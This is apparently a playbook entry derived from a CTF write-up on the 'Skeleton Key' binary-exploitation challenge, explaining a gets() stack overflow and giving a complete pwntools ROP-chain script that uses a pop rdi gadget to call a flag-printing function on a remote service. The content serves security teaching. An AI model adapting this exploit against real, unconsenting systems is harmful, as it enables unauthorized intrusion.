# Skeleton Key

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95F5EE28CCA39FAA`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/pwn/skeleton-key.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/skeleton-key.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

Stage two of the same investigation: another binary, recovered from the same bulletproof hosting server, same author. This one has no password prompt at all, straight to business.

## Concept

Reproduce the documented solution for Skeleton Key and recover the flag.

## Objective

Reproduce the documented solution for Skeleton Key and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Step 1: Same checks, different shape
- Step 2: Why a ROP gadget is needed this time
- Step 3: Build the ROP chain
- Flag

## Tools

python, pwntools, checksec, file

## Phases

### analysis: Step 1: Same checks, different shape

Reading main() shows the vulnerability sits right there, with no password gate in front of it: it reads input straight into a 64-byte stack buffer with gets(). The target this time is Wretched_Lock(int code), a function that checks whether its single integer argument equals the constant 0xdeadc0de, and if so, opens and prints the flag file. It is never called from main(), so it must be called directly.

```bash
checksec --file=Skeleton_Key
Stack: No canary found
NX:    NX enabled
PIE:   No PIE

nm Skeleton_Key | grep ' T '
0000000000401615 T gadgets
0000000000401578 T main
0000000000401507 T Wretched_Lock
```

**Expected:** shows the vulnerability sits right there, with no password gate in front of it: it reads input straight into a 64-byte stack buffer with gets().

### analysis: Step 2: Why a ROP gadget is needed this time

Unlike the previous challenge, the target function cannot simply be jumped to; it expects an argument, and on x86-64 the first integer argument of a function is passed in the rdi register, not on the stack. rdi must be controlled before jumping into Wretched_Lock. The binary conveniently ships its own tiny helper for exactly this, found via nm and confirmed by disassembly: This two-instruction snippet is a classic "ROP gadget": it pops the next value on the stack into rdi, then returns to whatev

Documented artifact:
0000000000401615 :
  401615: 5f    pop rdi
  401616: c3    ret

**Expected:** returns to whatever address comes right after it on the stack.

### analysis: Step 3: Build the ROP chain

A local test (confirming the local "flag.txt could not be found" error, proving the chain fired correctly) was run before launching the payload at the real remote service.

```python
from pwn import *
context.arch = 'amd64'
r = remote('{target_ip}', 5002)

offset = 0x40 + 8            # 64-byte buffer + saved rbp
pop_rdi = 0x401615           # pop rdi ; ret
wretched_lock = 0x401507     # Wretched_Lock(int)
magic = 0xdeadc0de

payload = b"A" * offset
payload += p64(pop_rdi)
payload += p64(magic)
payload += p64(wretched_lock)

r.sendline(payload)
r.interactive()
```

### flag_recovery: Flag

Lesson: Return-Oriented Programming lets an attacker reuse tiny snippets of the program's own code ("gadgets") to set up function arguments and bypass the NX (non-executable stack) protection entirely. ← Back to index

Documented artifact:

**Expected:** Return-Oriented Programming lets an attacker reuse tiny snippets of the program's own code ("gadgets") to set up function arguments and bypass the NX (non-executable stack) protection entirely.

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/pwn/skeleton-key.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/skeleton-key.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
